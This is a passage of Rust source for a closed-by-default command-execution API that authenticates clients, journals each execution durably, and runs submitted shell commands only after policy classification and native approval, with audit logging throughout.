//! Controlled machine executions API (MVP-1, Issue #16).
//!
//! Default-closed: production construction has no clients, so every
//! endpoint returns 503 until a separately approved provisioning step
//! exists. Tests use synthetic credentials only. This layer never
//! weakens policy classification or native approval: Blocked stays
//! blocked, NeedsApproval still requires the native dialog, and a
//! cancelled/expired approval never executes.

pub(crate) mod bindings;
mod search;

use crate::approval::AuditLogger;
use crate::command_policy::classify_submission;
use crate::pty_session::{PrecheckedError, PtySession, SessionManager};
use axum::http::{HeaderMap, StatusCode};
use chrono::Utc;
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet, VecDeque};
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use term_core::RiskLevel;
use tokio::sync::Notify;

pub const MAX_COMMAND_BYTES: usize = 8192;
const DEFAULT_JOURNAL_MAX_BYTES: u64 = 8 * 1024 * 1024;
const MAX_REGISTRY_EXECUTIONS: usize = 1024;
const JOURNAL_BOUND: &str = "executions journal exceeds bound";
const MAX_DETAIL_CHARS: usize = 512;
const MAX_OUTPUT_CHARS: usize = 8192;

#[derive(Clone)]
pub struct ClientGrant {
    pub client_id: String,
    /// Synthetic in tests; production provisioning is a separate approval.
    pub token: String,
    /// Sessions this client may bind. No wildcard in MVP-1.
    pub sessions: HashSet<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ExecutionState {
    Submitted,
    Classifying,
    AwaitingApproval,
    /// Durable side-effect intent committed before any PTY write;
    /// distinct from Running, which is published only after the
    /// write is proven. Recovery treats it as outcome_unknown.
    Dispatching,
    Running,
    Exited,
    Blocked,
    Denied,
    Cancelled,
    Expired,
    DeadlineExceeded,
    OutcomeUnknown,
    Failed,
}

impl ExecutionState {
    pub fn is_terminal(self) -> bool {
        matches!(
            self,
            Self::Exited
                | Self::Blocked
                | Self::Denied
                | Self::Cancelled
                | Self::Expired
                | Self::DeadlineExceeded
                | Self::OutcomeUnknown
                | Self::Failed
        )
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ExecutionEvent {
    pub seq: u64,
    pub kind: String,
    pub state: ExecutionState,
    pub exit_code: Option<i32>,
    pub detail: Option<String>,
    pub ts: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct ExecutionView {
    pub execution_id: String,
    pub client_id: String,
    pub session_id: String,
    pub turn_ref: Option<String>,
    pub state: ExecutionState,
    pub exit_code: Option<i32>,
    pub rule: Option<String>,
    pub created_at: String,
    pub updated_at: String,
    /// Set when a state could not be durably committed; the published
    /// state then remains the last persisted one and the service is
    /// stopped for new work rather than silently losing the fact.
    pub journal_error: Option<String>,
}

#[derive(Clone)]
struct Execution {
    id: String,
    client_id: String,
    session_id: String,
    idempotency_key: String,
    payload_hash: String,
    turn_ref: Option<String>,
    state: ExecutionState,
    exit_code: Option<i32>,
    rule: Option<String>,
    created_at: String,
    updated_at: String,
    events: VecDeque<ExecutionEvent>,
    next_seq: u64,
    cancel_requested: bool,
    deadline_exceeded: bool,
    submit_claimed: bool,
    recovered_gap: bool,
    journal_error: Option<String>,
}

impl Execution {
    fn view(&self) -> ExecutionView {
        ExecutionView {
            execution_id: self.id.clone(),
            client_id: self.client_id.clone(),
            session_id: self.session_id.clone(),
            turn_ref: self.turn_ref.clone(),
            state: self.state,
            exit_code: self.exit_code,
            rule: self.rule.clone(),
            created_at: self.created_at.clone(),
            updated_at: self.updated_at.clone(),
            journal_error: self.journal_error.clone(),
        }
    }
}

fn present<'de, D: serde::Deserializer<'de>, T: Deserialize<'de>>(
    d: D,
) -> Result<Option<T>, D::Error> {
    T::deserialize(d).map(Some)
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SubmitReq {
    #[serde(default)]
    pub binding_id: Option<String>,
    pub idempotency_key: String,
    pub session_id: String,
    #[serde(default, deserialize_with = "present")]
    pub command: Option<String>,
    #[serde(default, deserialize_with = "present")]
    operation: Option<search::Query>,
    #[serde(default)]
    pub turn_ref: Option<String>,
    #[serde(default)]
    pub timeout_secs: Option<u64>,
    #[serde(default)]
    pub approval_expiry_secs: Option<u64>,
}

struct Inner {
    executions: HashMap<String, Execution>,
    idempotency: HashMap<(String, String), String>,
    /// Next journal commit sequence. Every published state carries a
    /// strictly increasing sequence, assigned and appended under the
    /// registry lock: one sequential commit point, no out-of-order
    /// snapshots.
    next_commit_seq: u64,
    /// Once set, the journal is not a trustworthy fact source: new
    /// submissions and state publication stop explicitly (503 /
    /// unpublished) instead of treating a bad ledger as empty.
    journal_error: Option<String>,
}

impl Inner {
    fn new() -> Self {
        Self {
            executions: HashMap::new(),
            idempotency: HashMap::new(),
            next_commit_seq: 1,
            journal_error: None,
        }
    }
}

#[derive(Clone)]
pub struct ExecutionRegistry {
    bindings: Arc<Mutex<bindings::Pool>>,
    search_root: Option<Arc<search::Root>>,
    clients: Arc<Vec<ClientGrant>>,
    inner: Arc<Mutex<Inner>>,
    audit: AuditLogger,
    journal_path: Option<PathBuf>,
    cancel_grace: Duration,
    event_cap: usize,
    journal_max_bytes: u64,
    changed: Arc<Notify>,
}

fn payload_hash(parts: &[&str]) -> String {
    // SHA-256 over length-prefixed canonical encoding of every effective
    // parameter; length prefixes prevent field-boundary ambiguity.
    let mut msg = Vec::new();
    for part in parts {
        msg.extend_from_slice(&(part.len() as u64).to_be_bytes());
        msg.extend_from_slice(part.as_bytes());
    }
    sha256_hex(&msg)
}

#[allow(clippy::chunks_exact_to_as_chunks)]
fn sha256_hex(msg: &[u8]) -> String {
    const K: [u32; 64] = [
        0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4,
        0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe,
        0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f,
        0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7,
        0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc,
        0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
        0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116,
        0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
        0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7,
        0xc67178f2,
    ];
    let mut h: [u32; 8] = [
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab,
        0x5be0cd19,
    ];
    let bit_len = (msg.len() as u64) * 8;
    let mut data = msg.to_vec();
    data.push(0x80);
    while data.len() % 64 != 56 {
        data.push(0);
    }
    data.extend_from_slice(&bit_len.to_be_bytes());
    for chunk in data.chunks_exact(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes([
                chunk[i * 4],
                chunk[i * 4 + 1],
                chunk[i * 4 + 2],
                chunk[i * 4 + 3],
            ]);
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16]
                .wrapping_add(s0)
                .wrapping_add(w[i - 7])
                .wrapping_add(s1);
        }
        let (mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut hh) =
            (h[0], h[1], h[2], h[3], h[4], h[5], h[6], h[7]);
        for i in 0..64 {
            let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
            let ch = (e & f) ^ ((!e) & g);
            let t1 = hh
                .wrapping_add(s1)
                .wrapping_add(ch)
                .wrapping_add(K[i])
                .wrapping_add(w[i]);
            let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
            let maj = (a & b) ^ (a & c) ^ (b & c);
            let t2 = s0.wrapping_add(maj);
            hh = g;
            g = f;
            f = e;
            e = d.wrapping_add(t1);
            d = c;
            c = b;
            b = a;
            a = t1.wrapping_add(t2);
        }
        for (i, v) in [a, b, c, d, e, f, g, hh].iter().enumerate() {
            h[i] = h[i].wrapping_add(*v);
        }
    }
    h.iter().map(|v| format!("{v:08x}")).collect()
}

fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (x, y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

fn bounded(s: &str, max: usize) -> String {
    s.chars().take(max).collect()
}

impl ExecutionRegistry {
    /// Production default: no clients, interface closed.
    pub fn disabled(audit: AuditLogger) -> Self {
        Self {
            bindings: Default::default(),
            search_root: None,
            clients: Arc::new(Vec::new()),
            inner: Arc::new(Mutex::new(Inner::new())),
            audit,
            journal_path: None,
            cancel_grace: Duration::from_secs(5),
            event_cap: 256,
            journal_max_bytes: DEFAULT_JOURNAL_MAX_BYTES,
            changed: Arc::new(Notify::new()),
        }
    }

    /// Provisioning entry point: intentionally unused in production
    /// until a separate approval wires real clients.
    #[allow(dead_code)]
    pub fn with_clients(
        clients: Vec<ClientGrant>,
        audit: AuditLogger,
        journal_path: Option<PathBuf>,
    ) -> Self {
        let reg = Self {
            bindings: Default::default(),
            search_root: None,
            clients: Arc::new(clients),
            inner: Arc::new(Mutex::new(Inner::new())),
            audit,
            journal_path,
            cancel_grace: Duration::from_secs(5),
            event_cap: 256,
            journal_max_bytes: DEFAULT_JOURNAL_MAX_BYTES,
            changed: Arc::new(Notify::new()),
        };
        if reg.journal_path.is_none() && !reg.clients.is_empty() {
            // The journal is the execution fact source; an enabled
            // interface without one must not execute from memory only.
            reg.inner.lock().unwrap().journal_error =
                Some("executions journal is required when clients are provisioned".into());
        }
        reg.load_journal();
        reg
    }

    #[cfg(test)]
    fn with_test_options(mut self, grace: Duration, event_cap: usize) -> Self {
        self.cancel_grace = grace;
        self.event_cap = event_cap;
        self
    }

    #[cfg(test)]
    fn with_journal_max_bytes(mut self, max: u64) -> Self {
        self.journal_max_bytes = max;
        self
    }

    /// Registry-level journal health for provisioning/health wiring.
    #[allow(dead_code)]
    pub fn journal_error(&self) -> Option<String> {
        self.inner.lock().unwrap().journal_error.clone()
    }

    pub fn is_enabled(&self) -> bool {
        !self.clients.is_empty()
    }

    /// Derive client identity from the credential, never from the body.
    pub fn authenticate(&self, headers: &HeaderMap) -> Option<String> {
        let value = headers.get("authorization")?.to_str().ok()?;
        let token = value.strip_prefix("Bearer ")?;
        let mut matched = None;
        for client in self.clients.iter() {
            if constant_time_eq(token.as_bytes(), client.token.as_bytes()) {
                matched = Some(client.client_id.clone());
            }
        }
        matched
    }

    fn grant(&self, client_id: &str) -> Option<&ClientGrant> {
        self.clients.iter().find(|c| c.client_id == client_id)
    }

    fn record_json(exec: &Execution, commit_seq: u64) -> serde_json::Value {
        serde_json::json!({
            "commit_seq": commit_seq,
            "execution_id": exec.id,
            "client_id": exec.client_id,
            "session_id": exec.session_id,
            "idempotency_key": exec.idempotency_key,
            "payload_hash": exec.payload_hash,
            "turn_ref": exec.turn_ref,
            "state": exec.state,
            "exit_code": exec.exit_code,
            "rule": exec.rule,
            "cancel_requested": exec.cancel_requested,
            "created_at": exec.created_at,
            "updated_at": exec.updated_at,
            "next_seq": exec.next_seq,
            "events": exec.events.iter().collect::<Vec<_>>(),
        })
    }

    /// Append one record and sync it. Caller holds the registry lock, so
    /// appends are strictly ordered by commit sequence.
    fn append_record(&self, exec: &Execution, commit_seq: u64) -> Result<(), String> {
        let Some(path) = &self.journal_path else {
            return Err("executions journal is not configured".into());
        };
        let line = serde_json::to_string(&Self::record_json(exec, commit_seq))
            .map_err(|e| e.to_string())?;
        if let Ok(meta) = std::fs::metadata(path) {
            if meta.len() + line.len() as u64 + 1 > self.journal_max_bytes {
                return Err(JOURNAL_BOUND.into());
            }
        } else if line.len() as u64 + 1 > self.journal_max_bytes {
            return Err(JOURNAL_BOUND.into());
        }
        use std::io::Write;
        let mut f = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(path)
            .map_err(|e| format!("journal open failed: {e}"))?;
        writeln!(f, "{line}").map_err(|e| format!("journal write failed: {e}"))?;
        f.flush()
            .map_err(|e| format!("journal flush failed: {e}"))?;
        f.sync_all()
            .map_err(|e| format!("journal sync failed: {e}"))?;
        Ok(())
    }

    /// Rewrite the journal as the latest snapshot per execution
    /// (including `candidate`), atomically via temp file + rename.
    /// Keeps capacity sustainable without dropping idempotency facts;
    /// if even the compacted ledger exceeds the bound, the caller
    /// stops the service explicitly.
    fn compact_journal(&self, inner: &mut Inner, candidate: &Execution) -> Result<(), String> {
        let Some(path) = &self.journal_path else {
            return Err("executions journal is not configured".into());
        };
        let mut snapshots: Vec<Execution> = inner.executions.values().cloned().collect();
        match snapshots.iter_mut().find(|e| e.id == candidate.id) {
            Some(slot) => *slot = candidate.clone(),
            None => snapshots.push(candidate.clone()),
        }
        snapshots.sort_by(|a, b| {
            a.created_at
                .cmp(&b.created_at)
                .then_with(|| a.id.cmp(&b.id))
        });
        let mut seq = inner.next_commit_seq;
        let mut body = String::new();
        for exec in &snapshots {
            body.push_str(
                &serde_json::to_string(&Self::record_json(exec, seq)).map_err(|e| e.to_string())?,
            );
            body.push('\n');
            seq += 1;
        }
        if body.len() as u64 > self.journal_max_bytes {
            return Err(format!(
                "compacted executions journal ({} bytes) exceeds bound {}; service stopped",
                body.len(),
                self.journal_max_bytes
            ));
        }
        let tmp = path.with_extension("compact.tmp");
        {
            use std::io::Write;
            let mut f = std::fs::File::create(&tmp)
                .map_err(|e| format!("journal compaction create failed: {e}"))?;
            f.write_all(body.as_bytes())
                .map_err(|e| format!("journal compaction write failed: {e}"))?;
            f.sync_all()
                .map_err(|e| format!("journal compaction sync failed: {e}"))?;
        }
        std::fs::rename(&tmp, path)
            .map_err(|e| format!("journal compaction rename failed: {e}"))?;
        inner.next_commit_seq = seq;
        Ok(())
    }

    /// The single sequential commit point. `candidate` is persisted
    /// (append + sync, or compaction) while the registry lock is held;
    /// only on success may the caller publish it in memory. On failure
    /// the journal is marked untrustworthy and nothing is published:
    /// a terminal state a client observed is therefore always durable,
    /// and a lost commit recovers as outcome_unknown, never replayed.
    fn commit_candidate(&self, inner: &mut Inner, candidate: &Execution) -> Result<(), String> {
        if let Some(err) = &inner.journal_error {
            return Err(format!("executions journal unavailable: {err}"));
        }
        let seq = inner.next_commit_seq;
        match self.append_record(candidate, seq) {
            Ok(()) => inner.next_commit_seq += 1,
            Err(e) if e == JOURNAL_BOUND => {
                if let Err(e) = self.compact_journal(inner, candidate) {
                    inner.journal_error = Some(e.clone());
                    return Err(e);
                }
            }
            Err(e) => {
                inner.journal_error = Some(e.clone());
                return Err(e);
            }
        }
        self.audit
            .log_execution(&Self::record_json(candidate, inner.next_commit_seq - 1));
        Ok(())
    }

    fn load_journal(&self) {
        let Some(path) = &self.journal_path else {
            return;
        };
        let content = match std::fs::read_to_string(path) {
            Ok(c) => c,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return,
            Err(e) => {
                // A ledger that cannot be read is not an empty ledger:
                // stop the service rather than risk re-execution.
                self.inner.lock().unwrap().journal_error =
                    Some(format!("executions journal read failed: {e}"));
                return;
            }
        };
        let mut inner = self.inner.lock().unwrap();
        if inner.journal_error.is_some() {
            return;
        }
        let mut last_commit_seq = 0u64;
        let mut corrupt: Option<String> = None;
        for line in content.lines() {
            if line.trim().is_empty() {
                corrupt = Some("blank journal record".into());
                break;
            }
            let Ok(v) = serde_json::from_str::<serde_json::Value>(line) else {
                corrupt = Some("unparseable journal record".into());
                break;
            };
            let (Some(commit_seq), Some(id), Some(client), Some(session), Some(key), Some(hash)) = (
                v["commit_seq"].as_u64(),
                v["execution_id"].as_str(),
                v["client_id"].as_str(),
                v["session_id"].as_str(),
                v["idempotency_key"].as_str(),
                v["payload_hash"].as_str(),
            ) else {
                corrupt = Some("journal record missing identity fields".into());
                break;
            };
            if commit_seq <= last_commit_seq {
                corrupt = Some("journal commit sequence out of order".into());
                break;
            }
            last_commit_seq = commit_seq;
            let Ok(state) = serde_json::from_value::<ExecutionState>(v["state"].clone()) else {
                corrupt = Some("journal record has unknown state".into());
                break;
            };
            if let Some(prev) = inner.executions.get(id) {
                if prev.state.is_terminal() {
                    corrupt = Some("journal record after terminal state".into());
                    break;
                }
                if prev.client_id != client
                    || prev.session_id != session
                    || prev.idempotency_key != key
                    || prev.payload_hash != hash
                {
                    corrupt = Some("journal identity changed for execution".into());
                    break;
                }
            }
            let events: Vec<ExecutionEvent> =
                serde_json::from_value(v["events"].clone()).unwrap_or_default();
            if events.windows(2).any(|w| w[0].seq >= w[1].seq) {
                corrupt = Some("journal event sequence out of order".into());
                break;
            }
            let next_seq = v["next_seq"].as_u64().unwrap_or(0);
            if next_seq <= events.last().map(|e| e.seq).unwrap_or(0) {
                corrupt = Some("journal next_seq does not advance events".into());
                break;
            }
            let mut exec = Execution {
                id: id.to_string(),
                client_id: client.to_string(),
                session_id: session.to_string(),
                idempotency_key: key.to_string(),
                payload_hash: hash.to_string(),
                turn_ref: v["turn_ref"].as_str().map(str::to_string),
                state,
                exit_code: v["exit_code"].as_i64().map(|c| c as i32),
                rule: v["rule"].as_str().map(str::to_string),
                created_at: v["created_at"].as_str().unwrap_or_default().to_string(),
                updated_at: v["updated_at"].as_str().unwrap_or_default().to_string(),
                events: events.into_iter().collect(),
                next_seq,
                cancel_requested: v["cancel_requested"].as_bool().unwrap_or(false),
                deadline_exceeded: false,
                submit_claimed: false,
                recovered_gap: false,
                journal_error: None,
            };
            while exec.events.len() > self.event_cap {
                exec.events.pop_front();
                exec.recovered_gap = true;
            }
            if exec.events.is_empty() {
                exec.recovered_gap = true;
            }
            inner
                .idempotency
                .insert((client.to_string(), key.to_string()), id.to_string());
            inner.executions.insert(id.to_string(), exec);
            if inner.executions.len() > MAX_REGISTRY_EXECUTIONS {
                corrupt = Some("recovered executions exceed registry bound".into());
                break;
            }
        }
        inner.next_commit_seq = last_commit_seq + 1;
        if let Some(err) = corrupt {
            // Keep whatever was recovered as evidence, mark the gap, and
            // stop: never treat a bad ledger as empty and re-run work.
            inner.journal_error = Some(err.clone());
            for exec in inner.executions.values_mut() {
                exec.recovered_gap = true;
                exec.journal_error = Some(err.clone());
                if !exec.state.is_terminal() {
                    exec.state = ExecutionState::OutcomeUnknown;
                }
            }
            return;
        }
        // Restart: non-terminal executions are outcome_unknown and are
        // never replayed; persist that verdict through the same commit
        // point before publishing it.
        let pending: Vec<String> = inner
            .executions
            .values()
            .filter(|e| !e.state.is_terminal())
            .map(|e| e.id.clone())
            .collect();
        for id in pending {
            let mut candidate = inner.executions[&id].clone();
            candidate.state = ExecutionState::OutcomeUnknown;
            candidate.updated_at = Utc::now().to_rfc3339();
            push_event(
                &mut candidate,
                self.event_cap,
                "recovered_outcome_unknown",
                None,
            );
            match self.commit_candidate(&mut inner, &candidate) {
                Ok(()) => {
                    inner.executions.insert(id, candidate);
                }
                Err(e) => {
                    if let Some(exec) = inner.executions.get_mut(&id) {
                        exec.state = ExecutionState::OutcomeUnknown;
                        exec.recovered_gap = true;
                        exec.journal_error = Some(e);
                    }
                }
            }
        }
    }

    /// Publish a state transition only after it is durably committed.
    /// Returns false when the transition was not published (already
    /// terminal, or journal commit failed): callers must not act as if
    /// the new state happened, and must not execute on its basis.
    fn transition(
        &self,
        id: &str,
        state: ExecutionState,
        exit_code: Option<i32>,
        rule: Option<String>,
        detail: Option<String>,
    ) -> bool {
        let mut inner = self.inner.lock().unwrap();
        let Some(exec) = inner.executions.get(id) else {
            return false;
        };
        if exec.state.is_terminal() {
            return false; // terminal published exactly once
        }
        let (state, exit_code, detail) =
            if state == ExecutionState::Exited && !exec.submit_claimed && exec.cancel_requested {
                (ExecutionState::Cancelled, None, None)
            } else {
                (state, exit_code, detail)
            };
        let mut candidate = exec.clone();
        candidate.state = state;
        if exit_code.is_some() {
            candidate.exit_code = exit_code;
        }
        if rule.is_some() {
            candidate.rule = rule;
        }
        candidate.updated_at = Utc::now().to_rfc3339();
        push_event(
            &mut candidate,
            self.event_cap,
            "state",
            detail.map(|d| bounded(&d, MAX_DETAIL_CHARS)),
        );
        match self.commit_candidate(&mut inner, &candidate) {
            Ok(()) => {
                inner.executions.insert(id.to_string(), candidate);
                drop(inner);
                self.changed.notify_waiters();
                true
            }
            Err(e) => {
                if let Some(exec) = inner.executions.get_mut(id) {
                    exec.journal_error = Some(e);
                }
                false
            }
        }
    }

    fn push_detail_event(&self, id: &str, kind: &str, detail: String) -> bool {
        let mut inner = self.inner.lock().unwrap();
        let Some(exec) = inner.executions.get(id) else {
            return false;
        };
        if exec.state.is_terminal() && kind != "output" && kind != "output_gap" {
            return false;
        }
        let mut candidate = exec.clone();
        push_event(
            &mut candidate,
            self.event_cap,
            kind,
            Some(bounded(&detail, MAX_OUTPUT_CHARS)),
        );
        match self.commit_candidate(&mut inner, &candidate) {
            Ok(()) => {
                inner.executions.insert(id.to_string(), candidate);
                drop(inner);
                self.changed.notify_waiters();
                true
            }
            Err(e) => {
                if let Some(exec) = inner.executions.get_mut(id) {
                    exec.journal_error = Some(e);
                }
                false
            }
        }
    }

    fn flags(&self, id: &str) -> (bool, bool, bool) {
        let inner = self.inner.lock().unwrap();
        match inner.executions.get(id) {
            Some(e) => (
                e.state.is_terminal(),
                e.cancel_requested,
                e.deadline_exceeded,
            ),
            None => (true, false, false),
        }
    }

    pub fn submit(
        &self,
        client_id: &str,
        req: SubmitReq,
        sessions: &SessionManager,
    ) -> Result<(ExecutionView, bool), (StatusCode, String)> {
        // Total deadline fixed at original receipt: reservation,
        // journal commit, scheduling, approval and gate waits count.
        let received_at = Instant::now();
        if req.command.is_some() == req.operation.is_some()
            || req
                .command
                .as_ref()
                .is_some_and(|c| c.trim().is_empty() || c.len() > MAX_COMMAND_BYTES)
        {
            return Err((StatusCode::BAD_REQUEST, "command empty or too large".into()));
        }
        if req.idempotency_key.is_empty() || req.idempotency_key.len() > 128 {
            return Err((StatusCode::BAD_REQUEST, "invalid idempotency_key".into()));
        }
        let grant = self
            .grant(client_id)
            .ok_or((StatusCode::UNAUTHORIZED, "unknown client".into()))?;
        if !grant.sessions.contains(&req.session_id) {
            return Err((
                StatusCode::FORBIDDEN,
                "session not granted to this client".into(),
            ));
        }
        let session = sessions
            .get_for_execution(&req.session_id)
            .ok_or((StatusCode::NOT_FOUND, "session not found".into()))?;
        self.check_binding(client_id, &req, &session, sessions)?;
        let action = match &req.operation {
            Some(q) => search::Action::prepare(self, client_id, &req, q)?,
            None => search::Action::Shell(req.command.clone().expect("exclusive command")),
        };
        let timeout_secs = if req.operation.is_some() {
            req.timeout_secs.unwrap_or(5).clamp(1, 15)
        } else {
            req.timeout_secs.unwrap_or(300).clamp(1, 3600)
        };
        let approval_expiry_secs = req.approval_expiry_secs.unwrap_or(300).clamp(1, 3600);
        let hash = payload_hash(&[
            client_id,
            &req.session_id,
            &action.identity(),
            req.turn_ref.as_deref().unwrap_or(""),
            &timeout_secs.to_string(),
            &approval_expiry_secs.to_string(),
        ]);

        let hash = if req.operation.is_some() {
            payload_hash(&["operation-v1", &hash])
        } else {
            hash
        };
        // Preserve unbound journal hashes. Bound requests also pin the binding.
        let hash = match &req.binding_id {
            Some(id) => payload_hash(&[&hash, id]),
            None => hash,
        };

        // One critical section for the whole reservation: idempotency,
        // session ownership (bound to this execution id), and the
        // durable Submitted commit. Concurrent same-key submits
        // serialize here and replay the original; concurrent
        // same-session submits get exactly one winner. Nothing is
        // published or executed before the commit succeeds.
        let (view, id) = {
            let mut inner = self.inner.lock().unwrap();
            if let Some(existing_id) = inner
                .idempotency
                .get(&(client_id.to_string(), req.idempotency_key.clone()))
                .cloned()
            {
                let exec = &inner.executions[&existing_id];
                if exec.payload_hash != hash {
                    return Err((
                        StatusCode::CONFLICT,
                        "idempotency_key already used with a different payload".into(),
                    ));
                }
                return Ok((exec.view(), false));
            }
            if let Some(err) = &inner.journal_error {
                return Err((
                    StatusCode::SERVICE_UNAVAILABLE,
                    format!("executions journal unavailable, not executed: {err}"),
                ));
            }
            if inner.executions.len() >= MAX_REGISTRY_EXECUTIONS {
                return Err((
                    StatusCode::SERVICE_UNAVAILABLE,
                    "executions registry bound reached; service stopped for new work".into(),
                ));
            }
            if inner
                .executions
                .values()
                .any(|e| e.session_id == req.session_id && !e.state.is_terminal())
            {
                return Err((
                    StatusCode::CONFLICT,
                    "session has an active execution".into(),
                ));
            }
            // A previous execution that already reached a published
            // terminal state may still hold the session binding until
            // its drive task releases it; release exactly that binding.
            if let Some(prev) = session.managed_execution_id() {
                let prev_terminal = inner.executions.get(&prev).is_some_and(|e| {
                    e.state.is_terminal() && e.state != ExecutionState::OutcomeUnknown
                });
                if prev_terminal {
                    session.release_managed(&prev);
                }
            }
            let now = Utc::now().to_rfc3339();
            let mut exec = Execution {
                id: uuid::Uuid::new_v4().simple().to_string(),
                client_id: client_id.to_string(),
                session_id: req.session_id.clone(),
                idempotency_key: req.idempotency_key.clone(),
                payload_hash: hash,
                turn_ref: req.turn_ref.clone(),
                state: ExecutionState::Submitted,
                exit_code: None,
                rule: None,
                created_at: now.clone(),
                updated_at: now,
                events: VecDeque::new(),
                next_seq: 1,
                cancel_requested: false,
                deadline_exceeded: false,
                submit_claimed: false,
                recovered_gap: false,
                journal_error: None,
            };
            push_event(&mut exec, self.event_cap, "submitted", None);
            session
                .try_bind_managed(client_id, &exec.id)
                .map_err(|e| (StatusCode::CONFLICT, e))?;
            if let Err(e) = self.commit_candidate(&mut inner, &exec) {
                session.release_managed(&exec.id);
                return Err((
                    StatusCode::SERVICE_UNAVAILABLE,
                    format!("execution not persisted, not executed: {e}"),
                ));
            }
            let view = exec.view();
            let id = exec.id.clone();
            inner.idempotency.insert(
                (client_id.to_string(), req.idempotency_key.clone()),
                id.clone(),
            );
            inner.executions.insert(id.clone(), exec);
            (view, id)
        };
        let reg = self.clone();
        let command = action;
        tokio::spawn(async move {
            reg.drive(
                id,
                session,
                command,
                received_at + Duration::from_secs(timeout_secs),
                approval_expiry_secs,
            )
            .await;
        });
        Ok((view, true))
    }

    async fn drive(
        &self,
        id: String,
        session: Arc<PtySession>,
        command: search::Action,
        deadline: Instant,
        approval_expiry_secs: u64,
    ) {
        self.drive_inner(&id, &session, command, deadline, approval_expiry_secs)
            .await;
        // Release session ownership only at a published terminal state.
        // If the terminal commit failed, the execution stays
        // non-terminal with journal_error and the session stays frozen
        // under this execution rather than being handed on silently.
        // OutcomeUnknown keeps the session isolated until lawful
        // recovery; it is never auto-released for the next execution.
        let terminal = {
            let inner = self.inner.lock().unwrap();
            inner
                .executions
                .get(&id)
                .is_some_and(|e| e.state.is_terminal() && e.state != ExecutionState::OutcomeUnknown)
        };
        if terminal {
            session.release_managed(&id);
        }
    }

    async fn drive_inner(
        &self,
        id: &str,
        session: &Arc<PtySession>,
        command: search::Action,
        deadline: Instant,
        approval_expiry_secs: u64,
    ) {
        let id = id.to_string();
        let snap = session.snapshot();
        let (client_id, session_id) = {
            let inner = self.inner.lock().unwrap();
            let e = &inner.executions[&id];
            (e.client_id.clone(), e.session_id.clone())
        };
        let source = format!("executions:{client_id}");
        if !self.transition(&id, ExecutionState::Classifying, None, None, None) {
            return;
        }
        let action = command;
        let (command, decision) = match &action {
            search::Action::Shell(raw) => (raw.clone(), classify_submission(raw, snap.shell)),
            search::Action::Search(q, _) => (
                format!("search_text v1 (counts only) execution {id}"),
                q.policy(),
            ),
        };
        let rule = decision.matched_rule.clone();
        match decision.level {
            RiskLevel::Blocked => {
                self.audit.log(
                    &snap.owner,
                    &session_id,
                    &source,
                    &snap.cwd,
                    command.trim(),
                    &decision,
                    "blocked",
                );
                self.transition(
                    &id,
                    ExecutionState::Blocked,
                    None,
                    rule,
                    Some(decision.reason.clone()),
                );
                return;
            }
            RiskLevel::NeedsApproval => {
                self.transition(
                    &id,
                    ExecutionState::AwaitingApproval,
                    None,
                    rule.clone(),
                    Some(decision.reason.clone()),
                );
                let approval = self.audit.request_native_approval(
                    snap.owner.clone(),
                    session_id.clone(),
                    snap.title.clone(),
                    snap.cwd.clone(),
                    command.trim().to_string(),
                    decision.reason.clone(),
                );
                let approval_wait = Duration::from_secs(approval_expiry_secs)
                    .min(deadline.saturating_duration_since(Instant::now()));
                match tokio::time::timeout(approval_wait, approval).await {
                    Err(_) => {
                        self.audit.log(
                            &snap.owner,
                            &session_id,
                            &source,
                            &snap.cwd,
                            command.trim(),
                            &decision,
                            "expired",
                        );
                        self.transition(&id, ExecutionState::Expired, None, rule, None);
                        return;
                    }
                    Ok(false) => {
                        self.audit.log(
                            &snap.owner,
                            &session_id,
                            &source,
                            &snap.cwd,
                            command.trim(),
                            &decision,
                            "denied",
                        );
                        self.transition(&id, ExecutionState::Denied, None, rule, None);
                        return;
                    }
                    Ok(true) => {
                        self.audit.log(
                            &snap.owner,
                            &session_id,
                            &source,
                            &snap.cwd,
                            command.trim(),
                            &decision,
                            "approved",
                        );
                    }
                }
            }
            RiskLevel::Safe => {
                self.audit.log(
                    &snap.owner,
                    &session_id,
                    &source,
                    &snap.cwd,
                    command.trim(),
